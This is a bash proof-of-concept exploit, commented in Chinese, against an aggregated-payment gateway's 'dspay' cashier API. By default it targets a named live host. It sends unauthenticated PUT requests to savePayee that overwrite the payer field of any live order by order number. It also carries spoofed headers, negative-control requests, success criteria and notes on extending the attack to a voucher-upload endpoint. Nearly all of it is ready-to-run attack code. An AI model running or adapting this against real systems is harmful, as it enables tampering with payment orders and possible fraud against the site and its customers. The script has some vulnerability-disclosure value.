#!/usr/bin/env bash
# XYAdmin 聚合支付网关 · dspay 收款台
# PUT /prod-api/dspay/savePayee 零会话未鉴权改写任意存活订单的付款人信息
#
# 适用：Vue/Vite SPA + RuoYi 风格 /prod-api 的聚合支付/收银台（xcy 同栈克隆站均可）
# 危害：数据篡改（订单 payee 字段，完整性），订单号可直接来自请求 body，与调用者无绑定
# 合规：只用自有存活单号验证，改完回写原值；不要动他人订单
#
# 用法：bash poc.sh [HOST] [ORDER_NO] [CANARY_PAYEE]
set -u

HOST="${1:-https://xcy.jnrc8.com}"
ORDER="${2:-CYDSP20261118081040095068421}"   # 换成自己的存活单号
CANARY="${3:-kb-write-probe}"

vid=$(python3 -c 'import secrets;print(secrets.token_hex(16))')
ts=$(python3 -c 'import time;print(int(time.time()*1000))')

H=(-H "Visitorid: $vid"
   -H "Scheme: https:"
   -H "Timestamp: $ts"
   -H "Referer: $HOST/"
   -H "Origin: $HOST"
   -H "User-Agent: Mozilla/5.0 (Linux; Android 13) Chrome/131")

echo "== 0) 前置：订单存活确认（checkOrder）"
curl -sk --noproxy '*' "${H[@]}" "$HOST/prod-api/dspay/checkOrder/$ORDER"; echo
# 期望 200 {"code":200,"msg":"操作成功","data":{"encrypted":true,"payload":"..."}}
# 不存在单 -> {"code":500,"msg":"操作失败"}

echo "== 1) 主证：零会话 PUT savePayee（无任何 Cookie/Authorization）"
curl -sk --noproxy '*' -X PUT "${H[@]}" \
  -H "Content-Type: application/json" \
  -d "{\"order_no\":\"$ORDER\",\"payee\":\"$CANARY\"}" \
  "$HOST/prod-api/dspay/savePayee"; echo
# 期望 200 {"code":200,"msg":"操作成功","data":{"value":"ok"}}

echo "== 2) 负控 A：不存在的单号（排除无条件吐 ok）"
curl -sk --noproxy '*' -X PUT "${H[@]}" \
  -H "Content-Type: application/json" \
  -d '{"order_no":"CYDSP20260101000000000000000","payee":"kb-write-probe"}' \
  "$HOST/prod-api/dspay/savePayee"; echo
# 期望 200 {"code":500,"msg":"订单不存在"}

echo "== 3) 负控 B：空 payee（证明字段真被业务消费）"
curl -sk --noproxy '*' -X PUT "${H[@]}" \
  -H "Content-Type: application/json" \
  -d "{\"order_no\":\"$ORDER\",\"payee\":\"\"}" \
  "$HOST/prod-api/dspay/savePayee"; echo
# 期望 200 {"code":500,"msg":"请填写付款人信息"}

echo "== 4) 回滚：把 payee 写回原值（原值未知时留空会报错，改为与业务方确认）"
# curl -sk --noproxy '*' -X PUT "${H[@]}" -H "Content-Type: application/json" \
#   -d "{\"order_no\":\"$ORDER\",\"payee\":\"<原值>\"}" "$HOST/prod-api/dspay/savePayee"

# ---- 判据汇总 ----
# 主证 200 + code=200 + data.value=ok                 -> 未鉴权写成立
# 不存在单 "订单不存在" + 空值 "请填写付款人信息"      -> 请求确实进入业务层并按 order_no 作用
# 缺三头 / 出口不在白名单                              -> 网关「非法请求」，属环境问题不是漏洞不存在
# 字段名必须 order_no / payee（写 orderNo 回「订单号错误」）
#
# ---- 同族延伸（本条目未完成的部分）----
# uploadVoucher: POST /prod-api/dspay/uploadVoucher (multipart: file, order_no, id)
#   不带 id -> {"code":500,"msg":"Required request parameter 'id' for method parameter type Long is not present"}
#   说明已进入业务层，仅缺订单内部 Long id（前端取自 /dspay/orderNo，该接口需 Human-Token）
# payee 回读：同卡在 Human-Token，未证明资金实际改向